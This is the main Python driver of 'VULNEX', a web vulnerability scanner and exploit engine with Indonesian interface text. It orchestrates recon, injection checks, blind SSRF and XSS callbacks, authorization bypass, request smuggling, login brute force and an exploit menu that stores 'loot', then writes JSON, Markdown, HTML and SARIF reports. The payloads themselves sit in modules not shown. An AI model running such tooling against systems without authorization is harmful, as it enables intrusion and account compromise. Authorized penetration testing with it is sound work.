#!/usr/bin/env python3
import argparse
import asyncio
import json
import os
import re
import ssl
import sys
import time
from datetime import datetime
from urllib.parse import urlparse

from rich import box
from rich.console import Console, Group
from rich.live import Live
from rich.panel import Panel
from rich.progress import BarColumn, Progress, SpinnerColumn, TextColumn, TimeElapsedColumn
from rich.table import Table
from rich.text import Text

from core import (
    FINDINGS, LOG_LINES, MODULE_TESTS, SEV_BADGE, SEV_COLOR, SEV_ORDER, SEV_SHORT,
    TESTS, VERSION, badge, console,
    add_finding, get_params, log, make_session, merge_findings, normalize_url,
    set_module, set_profile, set_rate, set_tokens, tick,
)
import recon
import checks
import api
import authz
import brute as brute_mod
import framework
import adaptive
import crawler as crawler_mod
import exploit as exploit_mod
import oob as oob_mod
import crypto as crypto_mod
import race as race_mod
import cve as cve_mod
import cache as cache_mod
import sarif as sarif_mod
import smuggling as smuggle_mod
from pathlib import Path


def _tkpath():
    return Path(__file__).resolve().parent / ".workdir" / "token.txt"


SHOW_GUIDES = {"on": False}

ALL_MODULES = ["subdomain", "ports", "dirs", "sensitive", "crawl", "inj", "misconfig",
               "api", "abuse", "authz", "framework", "adaptive", "enum", "s3", "wp",
               "crypto", "race", "cache", "cve", "smuggle", "oob", "brute"]


def want(opts, name):
    mods = getattr(opts, "modules", None)
    if not mods:
        return True
    return name in mods


def stage(msg):
    if getattr(stage, "quiet", False):
        console.print(f"[dim]==> {msg}[/dim]")
    else:
        log(f"==> {msg}", "bold white")


class _NullLive:
    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False

    def update(self, *a, **k):
        pass


def banner(url, opts=None):
    head = Text()
    head.append(" VULNEX ", style="bold white on cyan")
    head.append(f"  v{VERSION}", style="bold cyan")
    head.append("   web vulnerability scanner + exploit engine", style="dim")

    info = Table.grid(padding=(0, 2))
    info.add_column(style="cyan", no_wrap=True, width=8)
    info.add_column(overflow="fold")
    info.add_row("target", f"[bold]{url}[/]")
    modes = []
    if getattr(opts, "safe", False):
        modes.append("[green]safe[/]")
    if getattr(opts, "only_vuln", False):
        modes.append("[cyan]only-vuln[/]")
    if getattr(opts, "token", None):
        modes.append("[magenta]token[/]")
    if getattr(opts, "proxy", None):
        modes.append("[magenta]proxy[/]")
    if getattr(opts, "rate", 0):
        modes.append(f"[magenta]rate {opts.rate}s[/]")
    if modes:
        info.add_row("mode", " · ".join(modes))
    return Panel(Group(head, info), box=box.ROUNDED, border_style="cyan",
                 padding=(0, 1), title="[dim]recon · vuln · exploit[/dim]",
                 title_align="right")


def severity_bar(counts, width=36):
    order = [("CRITICAL", "red"), ("HIGH", "dark_red"), ("MEDIUM", "yellow"),
             ("LOW", "blue"), ("INFO", "cyan")]
    total = sum(counts.values()) or 1
    parts = []
    for sev, col in order:
        n = counts.get(sev, 0)
        if n:
            seg = max(1, round(n / total * width))
            parts.append(f"[{col}]{'━' * seg}[/{col}]")
    return "".join(parts) or "[green]━ bersih[/green]"


def counts_inline(counts):
    return "  ".join(
        f"[dim]{SEV_SHORT[k]}[/] [bold]{counts.get(k, 0)}[/]"
        for k in ("CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"))


def build_dashboard(url, stage_name, pct, elapsed=None):
    counts = severity_counts(merged=True)
    st = Table.grid(padding=(0, 1))
    st.add_column(style="cyan", no_wrap=True, width=7)
    st.add_column()
    st.add_row("stage", f"[bold yellow]{stage_name}[/]")
    st.add_row("found", counts_inline(counts))
    st.add_row("tests", f"[bold]{TESTS['n']}[/] [dim]pemeriksaan[/]"
               + (f"  ·  [bold]{elapsed:.1f}s[/]" if elapsed is not None else ""))
    prog = Progress(SpinnerColumn(style="cyan"),
                    TextColumn("[dim]{task.percentage:>3.0f}%[/]"),
                    BarColumn(complete_style="cyan", finished_style="green",
                              pulse_style="cyan"),
                    expand=True)
    prog.add_task(stage_name, total=100, completed=pct)
    left = Panel(Group(st, prog), title="[bold]STATUS[/bold]",
                 border_style="cyan", padding=(0, 1))

    lg = Table.grid(padding=(0, 0))
    lg.add_column(overflow="ellipsis", no_wrap=True)
    for t in LOG_LINES[-11:]:
        lg.add_row(t)
    right = Panel(lg, title="[bold]AKTIVITAS[/bold]",
                  border_style="dim", padding=(0, 1))

    grid = Table.grid(expand=True, padding=(0, 1))
    grid.add_column(width=52)
    grid.add_column()
    grid.add_row(left, right)
    return grid


def run_scan(url, opts):
    url = normalize_url(url)
    host = urlparse(url).hostname
    if not host:
        console.print("[red]URL tidak valid[/red]")
        sys.exit(1)
    root = url.split("?")[0].rstrip("/")
    hdrs = {}
    for h in (getattr(opts, "header", []) or []) + (getattr(opts, "header_short", []) or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hdrs[k.strip()] = v.strip()
    if getattr(opts, "cookie", None):
        hdrs["Cookie"] = opts.cookie
    tok = getattr(opts, "token", None)
    if not tok:
        try:
            tf = _tkpath()
            if tf.exists():
                t2 = tf.read_text().strip()
                if t2:
                    tok = t2
                    log("[+] memakai token dari .workdir/token.txt", "cyan")
        except Exception:
            pass
    if tok:
        hdrs["Authorization"] = "Bearer " + tok
    if hdrs:
        log(f"[+] {len(hdrs)} header tambahan aktif", "cyan")
    if getattr(opts, "rate", 0):
        set_rate(opts.rate, getattr(opts, "jitter", 0))
        log(f"[+] throttle {opts.rate}s (+jitter {getattr(opts,'jitter',0)}s)", "cyan")
    session = make_session(timeout=opts.timeout, proxy=getattr(opts, "proxy", None),
                           pool=max(40, opts.threads), delay=getattr(opts, "rate", 0.0),
                           jitter=getattr(opts, "jitter", 0.0), headers=hdrs)
    set_tokens(tok, getattr(opts, "token_admin", None))
    set_profile(getattr(opts, "profile", "generic"))
    if getattr(opts, "profile", "generic") != "generic":
        log(f"[+] profil wordlist: {opts.profile}", "cyan")
    oob = None
    if getattr(opts, "oob", False):
        oob = oob_mod.OOB(base=opts.oob_server, timeout=opts.timeout, session=session)
        if not oob.register():
            oob = None
    stage.quiet = getattr(opts, "quiet", False)
    scan_start = time.time()
    step = 0
    total_steps = 14
    if opts.ports:
        total_steps += 1
    if opts.dirs:
        total_steps += 1
    if opts.sensitive:
        total_steps += 1
    if opts.vuln:
        total_steps += 22
    if getattr(opts, "brute", False) and not getattr(opts, "safe", False):
        total_steps += 1
    if getattr(opts, "oob", False):
        total_steps += 1

    with (live := (_NullLive() if getattr(opts, "quiet", False) else Live(build_dashboard(url, "INIT", 0), console=console, refresh_per_second=8))):

        def prog(name):
            nonlocal step
            step += 1
            live.update(build_dashboard(url, name, int(step / total_steps * 100)))

        stage("RECON: headers, fingerprint, html, host-header")
        resp = recon.check_security_headers(url, session)
        fp = recon.tech_fingerprint(url, session, resp) or {}
        techs = fp.get("tech", [])
        prof = adaptive.build_profile(url, session, resp, timeout=opts.timeout)
        set_module("recon")
        recon.analyze_html(url, session, resp)
        recon.check_host_header(url, session)
        recon.check_mixed_content(url, session, resp)
        recon.robots_sitemap(root, session)
        checks.check_tls(url, session)
        if urlparse(url).scheme == "https" and want(opts, "crypto"):
            stage("CRYPTO: TLS / cipher / sertifikat / hash klien")
            crypto_mod.analyze_tls(host, timeout=opts.timeout)
            crypto_mod.check_weak_hash_usage(crypto_mod.collect_js_texts(url, session, timeout=opts.timeout))
            prog("CRYPTO")
        recon.check_tor_like_404(url, session)
        if prof.get("html"):
            recon.check_upload_forms(url, session)
        prog("HEADERS")

        domain = urlparse(url).hostname
        if "." in domain and want(opts, "subdomain"):
            stage("SUBDOMAIN ENUM")
            recon.subdomain_enum(domain)
            prog("SUBDOMAINS")

        if opts.ports and want(opts, "ports"):
            stage("PORT SCAN + BANNER/PROTOCOL PROBE")
            recon.port_scan(domain, threads=250)
            prog("PORTS")

        if opts.sensitive and want(opts, "sensitive"):
            stage("SENSITIVE FILES + BACKUP GENERATION")
            recon.scan_sensitive(root, session, threads=opts.threads)
            prog("SENSITIVE")

        if opts.dirs and want(opts, "dirs"):
            stage("DIRECTORY BRUTEFORCE")
            recon.dir_bruteforce(root, session, threads=opts.threads, limit=opts.dir_limit)
            prog("DIRECTORIES")

        if opts.vuln:
            api_endpoints, all_eps, targets, crawl_data, openapi_doc = [], [], [], {}, None
            if want(opts, "crawl"):
                stage("CRAWL + PARAM MINER + OPENAPI")
                openapi_doc = crawler_mod.parse_openapi(root, session, timeout=opts.timeout)
                targets, crawl_data = crawler_mod.injection_targets(
                    root, session, url, openapi=openapi_doc, timeout=opts.timeout)
                prog("CRAWL")

            if oob:
                stage("OOB: suntik blind SSRF")
                oob_mod.blind_ssrf(root, targets, session, oob, timeout=opts.timeout)
                prog("OOB-SSRF")

            if want(opts, "api"):
                stage("API DISCOVERY + HARVEST DARI JS")
                set_module("api-discovery")
                api_endpoints = api.discover_api(root, session, threads=max(opts.threads, 30))
                harvested = recon.harvest_endpoints(url, session)
                all_eps = list(dict.fromkeys(api_endpoints + harvested))
                prog("API DISCOVERY")

            if want(opts, "inj"):
                stage("VULN: SQLi / XSS / LFI")
                checks.check_sqli(url, session)
                checks.check_xss(url, session)
                checks.check_lfi(url, session)
                prog("INJECTION")

            if want(opts, "inj"):
                stage("VULN: propagasi param ke injeksi")
                _hit = {"sqli": False, "xss": False, "ssti": False}
                for t in targets[:10]:
                    _base = t["url"].split("?")[0]
                    bu = checks.inject_query(_base, get_params(t["url"]), t["param"], "1")
                    if not _hit["sqli"]:
                        _hit["sqli"] = checks.check_sqli(bu, session)
                    if not _hit["xss"]:
                        _hit["xss"] = checks.check_xss(bu, session)
                    if not _hit["ssti"]:
                        _hit["ssti"] = checks.check_ssti(bu, session)
                    if all(_hit.values()):
                        break
                prog("PROPAGATION")

            if want(opts, "inj"):
                stage("VULN: SSTI / CMDi / SSRF / XXE")
                checks.check_ssti(url, session)
                checks.check_cmdi(url, session)
                checks.check_ssrf(url, session)
                checks.check_xxe(root, session, safe=getattr(opts, "safe", False))
                if oob:
                    oob_mod.blind_xxe(root, session, oob, timeout=opts.timeout)
                prog("SSTI/CMDi/SSRF/XXE")

            if want(opts, "misconfig"):
                stage("VULN: redirect / CORS / CRLF / host")
                checks.check_open_redirect(url, session)
                checks.check_cors(url, session)
                checks.check_crlf(root, session)
                prog("MISCONFIG")

            if want(opts, "inj"):
                stage("VULN: upload bypass (aktif)")
                if not getattr(opts, "safe", False) and crawl_data.get("forms"):
                    checks.check_upload_bypass(root, session, crawl_data["forms"],
                                              timeout=opts.timeout,
                                              cleanup=getattr(opts, "upload_cleanup", True))
                prog("UPLOAD")

            if want(opts, "inj"):
                stage("VULN: NoSQL / JSON injection")
                checks.check_nosqli(root, targets, session, timeout=opts.timeout,
                                safe=getattr(opts, "safe", False))
                prog("NOSQL")

            if want(opts, "misconfig"):
                stage("VULN: methods / WebDAV PUT / clickjacking / JWT")
                checks.check_http_methods(url, session, safe=getattr(opts, "safe", False))
                if not getattr(opts, "safe", False):
                    checks.check_webdav_write(root, session)
                checks.check_clickjacking(url, session)
                checks.check_jwt(url, session)
                checks.check_jwt_active(root, session, endpoints=all_eps, timeout=opts.timeout)
                prog("METHODS/JWT")

            if want(opts, "misconfig"):
                stage("VULN: GraphQL / CSRF / IDOR / rate-limit")
                checks.check_graphql(root, session)
                if prof.get("html"):
                    checks.check_csrf_pages(root, session)
                checks.check_idor(url, session)
                checks.check_waf_and_ratelimit(root, session)
                prog("GRAPHQL/CSRF/IDOR")

            if want(opts, "abuse"):
                stage("ABUSE: XFF bypass / timing enum / mutator publik")
                set_module("abuse")
                api.check_xff_ratelimit(root, session)
                api.check_login_timing(root, session)
                api.check_public_mutators(root, session, api_endpoints, safe=getattr(opts, "safe", False))
                if oob and not getattr(opts, "safe", False):
                    muts = [e for e in api_endpoints if api.MUTATOR_WORDS.search(e)]
                    oob_mod.blind_xss(root, session, muts, oob, timeout=opts.timeout)
                prog("ABUSE")

            if want(opts, "authz"):
                stage("AUTHZ MATRIX + ALT-AUTH BYPASS")
                authz.run_authz(root, session, all_eps, timeout=opts.timeout,
                                token_a=tok if tok else None, token_b=getattr(opts, "token_admin", None))
                prog("AUTHZ")

            if want(opts, "framework"):
                stage("FRAMEWORK: Next.js / header override / IP trust")
                framework.nextjs_checks(root, session, techs, all_eps, timeout=opts.timeout)
                framework.header_override(root, session, all_eps, timeout=opts.timeout)
                framework.ip_trust(root, session, timeout=opts.timeout)
                prog("FRAMEWORK")

            if want(opts, "adaptive"):
                stage("ADAPTIVE: stack-specific + key probe")
                adaptive.run_adaptive(root, session, prof, resp, timeout=opts.timeout)
                api.probe_key_params(root, session, resp.text if resp is not None else "", timeout=opts.timeout)
                prog("ADAPTIVE")

            if want(opts, "enum"):
                stage("ENUMERASI KUNCI + PII")
                api.check_enumeration(root, all_eps, session, limit=getattr(opts, "enum_limit", 500), timeout=opts.timeout)
                prog("ENUM")

            if want(opts, "race") and getattr(opts, "race", True) and not getattr(opts, "safe", False):
                stage("ADVANCED: race condition")
                race_mod.detect(root, session, all_eps, timeout=opts.timeout)
                prog("RACE")

            if want(opts, "cache") and getattr(opts, "cache", True):
                stage("ADVANCED: web cache deception / poisoning")
                cache_mod.detect_layer(root, session, timeout=opts.timeout)
                cache_mod.deception(root, session, all_eps, timeout=opts.timeout)
                cache_mod.poisoning(root, session, timeout=opts.timeout)
                prog("CACHE")

            if want(opts, "cve") and getattr(opts, "cve", True):
                stage("ADVANCED: CVE lookup dari versi")
                vers = cve_mod.collect_versions(
                    {k: v for k, v in (resp.headers.items() if resp is not None else [])},
                    resp.text if resp is not None else "",
                    crypto_mod.collect_js_texts(url, session, limit=3, timeout=opts.timeout))
                cve_mod.check(vers, session, timeout=opts.timeout)
                prog("CVE")

            if getattr(opts, "smuggle", False) and want(opts, "smuggle") and not getattr(opts, "safe", False):
                stage("ADVANCED: HTTP request smuggling")
                _pu = urlparse(url)
                smuggle_mod.check(domain,
                                  port=_pu.port or (443 if _pu.scheme == "https" else 80),
                                  tls=_pu.scheme == "https", timeout=opts.timeout)
                prog("SMUGGLE")

            if want(opts, "s3"):
                stage("S3 BUCKET ANON + ERROR FINGERPRINT")
                set_module("s3")
                api.check_s3(url, session, safe=getattr(opts, "safe", False))
                api.check_error_fingerprint(root, session)
                prog("S3/ERROR")

            if want(opts, "wp"):
                stage("VULN: basic-auth brute + WordPress")
                set_module("auth-wordpress")
                checks.check_basic_auth(root, session, ["/", "/admin", "/login", "/wp-admin/", "/manager/html", "/phpmyadmin/"], tries=14)
                body = resp.text if resp is not None else ""
                if "wp-content" in body or "wp-includes" in body or "wordpress" in body.lower():
                    checks.check_wp(root, session)
                prog("AUTH/WORDPRESS")

            if getattr(opts, "brute", False) and not getattr(opts, "safe", False):
                stage("BRUTE-FORCE LOGIN")
                brute_mod.run_brute(root, session, timeout=opts.timeout, size=getattr(opts, "brute_size", 800))
                prog("BRUTE")

        if oob:
            stage(f"OOB: menunggu callback {getattr(opts, 'oob_wait', 20)}s")
            hits = oob.wait(getattr(opts, "oob_wait", 20))
            oob.report(hits)
            oob.close()
            prog("OOB-WAIT")

        elapsed = time.time() - scan_start
        live.update(build_dashboard(url, "SELESAI", 100, elapsed))

    return url, elapsed


def severity_counts(merged=False):
    c = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0, "INFO": 0}
    src = merge_findings() if merged else FINDINGS
    for f in src:
        c[f["sev"]] = c.get(f["sev"], 0) + 1
    return c


def _fit(widths, avail, minimum=8):
    """Skalakan bobot kolom agar pas di `avail` (hindari collapse rich)."""
    total = sum(widths)
    if total <= 0:
        return widths
    out = [max(minimum, int(w / total * avail)) for w in widths]
    while sum(out) > avail:
        i = out.index(max(out))
        if out[i] <= minimum:
            break
        out[i] -= 1
    return out


def build_report_table():
    rows = sorted(merge_findings(),
                  key=lambda x: (SEV_ORDER.get(x["sev"], 9),
                                 0 if x.get("confidence") == "confirmed" else 1,
                                 x["title"]))
    W = console.width
    fixed = 3 + 6 + 2            # #, SEV, OK
    overhead = fixed + (3 * 2) + 4
    avail = max(24, W - overhead)

    if W >= 106:
        ratios = [28, 40, 28]
        names = ["TEMUAN", "DETAIL", "LOKASI"]
    elif W >= 76:
        ratios = [46, 54]
        names = ["TEMUAN", "LOKASI"]
    else:
        ratios = [100]
        names = ["TEMUAN"]
    widths = _fit(ratios, avail)

    tbl = Table(box=box.SIMPLE_HEAD, header_style="bold cyan", expand=False,
                padding=(0, 1), show_edge=False, pad_edge=False,
                title=f"[bold]HASIL TEMUAN[/]  [dim]{len(rows)} temuan · {TESTS['n']} tes[/]",
                title_justify="left")
    tbl.add_column("#", width=3, justify="right", style="dim", no_wrap=True)
    tbl.add_column("SEV", width=6, no_wrap=True)
    tbl.add_column("OK", width=2, justify="center", no_wrap=True)
    for name, w in zip(names, widths):
        tbl.add_column(name, width=w, no_wrap=True, overflow="ellipsis")

    for i, f in enumerate(rows, 1):
        title = f["title"] + (f" (x{f['count']})" if f.get("count", 1) > 1 else "")
        conf = "[green]✓[/]" if f.get("confidence") == "confirmed" else "[yellow]?[/]"
        head = [str(i), badge(f["sev"]), conf, title]
        if len(names) == 3:
            tail = [f["detail"], f["path"]]
        elif len(names) == 2:
            tail = [f["path"]]
        else:
            tail = []
        tbl.add_row(*(head + tail))
    return tbl


def exploit_panels(limit=10):
    panels = []
    rows = sorted(merge_findings(), key=lambda x: (SEV_ORDER.get(x["sev"], 9), x["title"]))
    shown = 0
    seen = set()
    for f in rows:
        if not f.get("exploit") or f["title"] in seen:
            continue
        seen.add(f["title"])
        if shown >= limit:
            break
        def _clean(x):
            return re.sub(r"^\s*\d+\.\s*", "", str(x))
        lines = "\n".join(f"   {i}. {_clean(st)}" for i, st in enumerate(f["exploit"], 1))
        extra = ""
        if f.get("tool"):
            extra += f"\n[cyan]tool[/]  {f['tool']}"
        if f.get("fix"):
            extra += f"\n[cyan]fix[/]   {f['fix']}"
        panels.append(Panel(
            f"{badge(f['sev'])} [bold]{f['title']}[/]"
            + (f"  [dim]{f['path']}[/]" if f["path"] else "") + "\n\n" + lines + extra,
            border_style=SEV_COLOR.get(f["sev"], "white"), padding=(0, 1),
            title=f"[dim]#{shown + 1}[/dim]", title_align="left"))
        shown += 1
    return panels


def exploit_table():
    menu = exploit_mod.build_menu(merge_findings())
    if not menu:
        return None
    W = console.width
    tbl = Table(box=box.SIMPLE_HEAD, header_style="bold cyan", expand=False,
                padding=(0, 1), show_edge=False, pad_edge=False)
    tbl.add_column("#", width=3, justify="right", style="dim", no_wrap=True)
    show_mode = W >= 76
    show_target = W >= 92
    if show_mode:
        tbl.add_column("MODE", width=5, no_wrap=True)
    tbl.add_column("AKSI", width=max(18, min(38, W - 30)), no_wrap=True, overflow="ellipsis")
    if show_target:
        tbl.add_column("TARGET", no_wrap=True, overflow="ellipsis")
    style = {"read": "[green]read[/]", "write": "[red]wrt[/]", "auth": "[magenta]auth[/]"}
    for n, f, fn, mode, desc in menu:
        row = [str(n)]
        if show_mode:
            row.append(style.get(mode, mode))
        row.append(desc)
        if show_target:
            row.append(f.get("path", ""))
        tbl.add_row(*row)
    return Panel(tbl, title=f"[bold]EKSPLOIT TERSEDIA[/bold] [dim]({len(menu)})[/dim]",
                 border_style="magenta", padding=(0, 1),
                 subtitle="[dim]vulnex <url> --exploit-menu  ·  --exploit 1,3 --yes[/dim]",
                 subtitle_align="left")


def print_summary(url, elapsed):
    counts = severity_counts(merged=True)
    rows = sorted(merge_findings(), key=lambda x: (SEV_ORDER.get(x["sev"], 9), x["title"]))
    conf_n = sum(1 for f in rows if f.get("confidence") == "confirmed")
    console.print()
    console.print(build_report_table())

    left = Panel(
        Group(Text.from_markup(severity_bar(counts, 40)),
              Text.from_markup(counts_inline(counts)),
              Text.from_markup(
                  f"[bold]{len(rows)}[/] temuan · [green]{conf_n} confirmed[/] · "
                  f"[yellow]{len(rows) - conf_n} suspected[/] · "
                  f"[bold]{TESTS['n']}[/] tes · [bold]{elapsed:.1f}s[/]")),
        title="[bold]RINGKASAN[/bold]", border_style="green", padding=(0, 1))

    mods = Table(box=None, show_header=False, padding=(0, 1))
    mods.add_column(style="dim", no_wrap=True)
    mods.add_column(justify="right", no_wrap=True)
    for m, n in sorted(MODULE_TESTS.items(), key=lambda x: -x[1])[:8]:
        if n:
            mods.add_row(m, f"[bold]{n}[/]")
    right = Panel(mods, title="[bold]TES PER MODUL[/bold]", border_style="dim", padding=(0, 1))

    if MODULE_TESTS:
        grid = Table.grid(expand=True, padding=(0, 1))
        grid.add_column(ratio=3)
        grid.add_column(ratio=2)
        grid.add_row(left, right)
        console.print(grid)
    else:
        console.print(left)

    et = exploit_table()
    if et:
        console.print(et)
    if SHOW_GUIDES["on"]:
        for p in exploit_panels():
            console.print(p)


def footer(url, jpath, mpath, hpath=None, spath=None):
    host = urlparse(url).netloc.replace(":", "_")
    body = Table.grid(padding=(0, 2))
    body.add_column(style="cyan", no_wrap=True, width=9)
    body.add_column(overflow="fold")
    rep = f"[bold]{hpath}[/bold]\n[dim]{mpath}\n{jpath}[/dim]" if hpath else f"{jpath}\n[dim]{mpath}[/dim]"
    if spath:
        rep += f"\n[dim]{spath}[/dim]"
    body.add_row("laporan", rep)
    body.add_row("loot", f"[dim].workdir/loot/{host}/[/dim]")
    body.add_row("eksploit", f"[bold]vulnex {url} --exploit-menu[/bold]")
    body.add_row("", "[dim]atau  --exploit 1,3 --yes[/dim]")
    console.print(Panel(body, box=box.ROUNDED, border_style="cyan", padding=(0, 1),
                        title="[bold]SELANJUTNYA[/bold]", title_align="left"))


def save_report(url, extra=None):
    os.makedirs("./.workdir/reports", exist_ok=True)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    host = urlparse(url).netloc.replace(":", "_")
    merged = sorted(merge_findings(),
                    key=lambda x: (SEV_ORDER.get(x["sev"], 9), 0 if x.get("confidence") == "confirmed" else 1, x["title"]))
    payload = {
        "target": url,
        "scanned_at": datetime.now().isoformat(),
        "counts": severity_counts(merged=True),
        "tests_run": TESTS["n"],
        "module_tests": dict(MODULE_TESTS),
        "findings": merged,
        "extra": extra or {},
    }
    jpath = "./.workdir/reports/" + host + "_" + ts + ".json"
    with open(jpath, "w") as fh:
        json.dump(payload, fh, indent=2)
    mpath = "./.workdir/reports/" + host + "_" + ts + ".md"
    with open(mpath, "w") as fh:
        conf = sum(1 for f in merged if f.get("confidence") == "confirmed")
        fh.write(f"# Security Scan Report\n\n- Target: `{url}`\n- Waktu: {payload['scanned_at']}\n"
                 f"- Total tes: {TESTS['n']}\n- Skor: {payload['counts']}\n"
                 f"- Temuan: {len(merged)} ({conf} confirmed, {len(merged) - conf} suspected)\n\n")
        fh.write("## Tes per modul\n\n| Modul | Request |\n|---|---|\n")
        for m, n in sorted(MODULE_TESTS.items(), key=lambda x: -x[1]):
            fh.write(f"| {m} | {n} |\n")
        fh.write("\n## Temuan\n\n| # | SEV | Conf | Temuan | Detail | Path |\n|---|-----|------|--------|--------|------|\n")
        for i, f in enumerate(merged, 1):
            det = f["detail"] + (f" (x{f['count']})" if f.get("count", 1) > 1 else "")
            fh.write(f"| {i} | {f['sev']} | {f.get('confidence','suspected')} | {f['title']} | {det} | `{f['path']}` |\n")
        fh.write("\n## Panduan Eksploitasi\n\n")
        for i, f in enumerate(merged, 1):
            if f.get("exploit"):
                fh.write(f"### {i}. [{f['sev']}] {f['title']}\n\n")
                if f["path"]:
                    fh.write(f"- Path: `{f['path']}`\n")
                if f.get("proof"):
                    fh.write(f"- Bukti: `{json.dumps(f['proof'])[:300]}`\n")
                for s in f["exploit"]:
                    fh.write(f"  - {s}\n")
                if f.get("tool"):
                    fh.write(f"- Tool: {f['tool']}\n")
                if f.get("fix"):
                    fh.write(f"- Fix: {f['fix']}\n")
                fh.write("\n")
    hpath = "./.workdir/reports/" + host + "_" + ts + ".html"
    try:
        _write_html(hpath, url, merged, payload, conf)
    except Exception as e:
        log(f"HTML report gagal: {e}", "yellow")
        hpath = None
    spath = "./.workdir/reports/" + host + "_" + ts + ".sarif"
    try:
        with open(spath, "w") as fh:
            json.dump(sarif_mod.build(url, merged, payload, VERSION), fh, indent=2)
    except Exception as e:
        log(f"SARIF gagal: {e}", "yellow")
        spath = None
    return jpath, mpath, hpath, spath


def _write_html(path, url, rows, payload, conf_n):
    import html as _h
    sev_color = {"CRITICAL": "#dc2626", "HIGH": "#ea580c", "MEDIUM": "#ca8a04",
                 "LOW": "#2563eb", "INFO": "#0891b2"}
    c = payload["counts"]
    cards = "".join(
        f'<div class="card" style="border-color:{sev_color[k]}">'
        f'<div class="n" style="color:{sev_color[k]}">{c.get(k, 0)}</div>'
        f'<div class="l">{k.title()}</div></div>'
        for k in ("CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"))

    trs = []
    for i, f in enumerate(rows, 1):
        col = sev_color.get(f["sev"], "#666")
        conf = "✓" if f.get("confidence") == "confirmed" else "?"
        trs.append(
            f'<tr><td class="dim">{i}</td>'
            f'<td><span class="sev" style="background:{col}">{f["sev"][:4]}</span></td>'
            f'<td class="c">{conf}</td>'
            f'<td><b>{_h.escape(f["title"])}</b></td>'
            f'<td>{_h.escape(f["detail"][:220])}</td>'
            f'<td class="mono">{_h.escape(f["path"])}</td></tr>')

    details = []
    for i, f in enumerate(rows, 1):
        if not (f.get("exploit") or f.get("proof") or f.get("fix")):
            continue
        col = sev_color.get(f["sev"], "#666")
        blocks = ""
        if f.get("proof"):
            blocks += f'<div class="k">Bukti</div><pre>{_h.escape(json.dumps(f["proof"], indent=1))}</pre>'
        if f.get("exploit"):
            steps = "".join(f"<li>{_h.escape(st)}</li>" for st in f["exploit"])
            blocks += f'<div class="k">Langkah eksploitasi</div><ol>{steps}</ol>'
        if f.get("tool"):
            blocks += f'<div class="k">Tool</div><div class="mono">{_h.escape(f["tool"])}</div>'
        if f.get("fix"):
            blocks += f'<div class="k">Perbaikan</div><div>{_h.escape(f["fix"])}</div>'
        details.append(
            f'<div class="f"><div class="ft"><span class="sev" style="background:{col}">'
            f'{f["sev"]}</span> #{i} {_h.escape(f["title"])}'
            f'<span class="dim mono"> {_h.escape(f["path"])}</span></div>{blocks}</div>')

    mods = "".join(f"<tr><td>{_h.escape(m)}</td><td class=mono>{n}</td></tr>"
                   for m, n in sorted(payload.get("module_tests", {}).items(), key=lambda x: -x[1]) if n)
    html_doc = f"""<!doctype html><html lang="id"><head><meta charset="utf-8">
<title>VULNEX — {_h.escape(url)}</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
:root{{color-scheme:dark}}
*{{box-sizing:border-box}}
body{{margin:0;background:#0b1020;color:#e6edf3;font:14px/1.55 ui-sans-serif,system-ui,-apple-system,Segoe UI,Roboto,sans-serif}}
.wrap{{max-width:1180px;margin:0 auto;padding:28px 20px 60px}}
header{{display:flex;align-items:baseline;gap:12px;flex-wrap:wrap;border-bottom:1px solid #1f2a44;padding-bottom:14px}}
.brand{{font-weight:800;font-size:22px;letter-spacing:.5px;background:linear-gradient(90deg,#22d3ee,#a78bfa);-webkit-background-clip:text;background-clip:text;color:transparent}}
.tag{{color:#7c8aa5;font-size:12px;text-transform:uppercase;letter-spacing:.14em}}
.target{{margin:18px 0 6px;font-size:15px;color:#9fb0c9}}
.target b{{color:#e6edf3}}
.cards{{display:grid;grid-template-columns:repeat(5,1fr);gap:10px;margin:20px 0}}
.card{{background:#111832;border:1px solid #1f2a44;border-left:4px solid;border-radius:10px;padding:12px 14px}}
.card .n{{font-size:26px;font-weight:800;line-height:1}}
.card .l{{color:#7c8aa5;font-size:11px;text-transform:uppercase;letter-spacing:.12em;margin-top:4px}}
.meta{{display:flex;gap:18px;flex-wrap:wrap;color:#7c8aa5;font-size:12.5px;margin-bottom:22px}}
h2{{font-size:15px;text-transform:uppercase;letter-spacing:.12em;color:#9fb0c9;margin:30px 0 10px;border-bottom:1px solid #1f2a44;padding-bottom:8px}}
table{{width:100%;border-collapse:collapse;font-size:13px}}
th{{text-align:left;color:#7c8aa5;font-weight:600;font-size:11px;text-transform:uppercase;letter-spacing:.1em;padding:8px 10px;border-bottom:1px solid #1f2a44}}
td{{padding:9px 10px;border-bottom:1px solid #141d33;vertical-align:top}}
tr:hover td{{background:#0f1730}}
.sev{{display:inline-block;padding:2px 6px;border-radius:4px;color:#fff;font-weight:800;font-size:10px;letter-spacing:.06em}}
.dim{{color:#6b7a93}}
.c{{text-align:center}}
.mono{{font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:12px;color:#8fb6d9;word-break:break-all}}
.f{{background:#111832;border:1px solid #1f2a44;border-radius:10px;padding:14px 16px;margin:10px 0}}
.ft{{font-weight:700;margin-bottom:8px}}
.k{{color:#7c8aa5;font-size:11px;text-transform:uppercase;letter-spacing:.1em;margin:12px 0 4px}}
pre{{background:#0a1226;border:1px solid #1b2740;border-radius:8px;padding:10px;overflow:auto;font-size:12px;color:#a5d6ff}}
ol,ul{{margin:4px 0 0 20px;padding:0}} li{{margin:2px 0}}
footer{{margin-top:36px;color:#4f5d75;font-size:11.5px;border-top:1px solid #1f2a44;padding-top:12px}}
@media print{{body{{background:#fff;color:#111}} .card,.f,pre{{background:#fff;border-color:#ddd}} .brand{{color:#111}}}}
</style></head><body><div class="wrap">
<header><span class="brand">VULNEX</span><span class="tag">v{VERSION} · security report</span></header>
<div class="target">Target <b>{_h.escape(url)}</b></div>
<div class="cards">{cards}</div>
<div class="meta"><span>{len(rows)} temuan · {conf_n} confirmed</span><span>{payload['tests_run']} tes</span>
<span>{_h.escape(payload['scanned_at'][:19].replace('T',' '))}</span></div>
<h2>Temuan</h2>
<table><thead><tr><th>#</th><th>Sev</th><th>OK</th><th>Temuan</th><th>Detail</th><th>Lokasi</th></tr></thead>
<tbody>{''.join(trs)}</tbody></table>
<h2>Detail &amp; eksploitasi</h2>{''.join(details)}
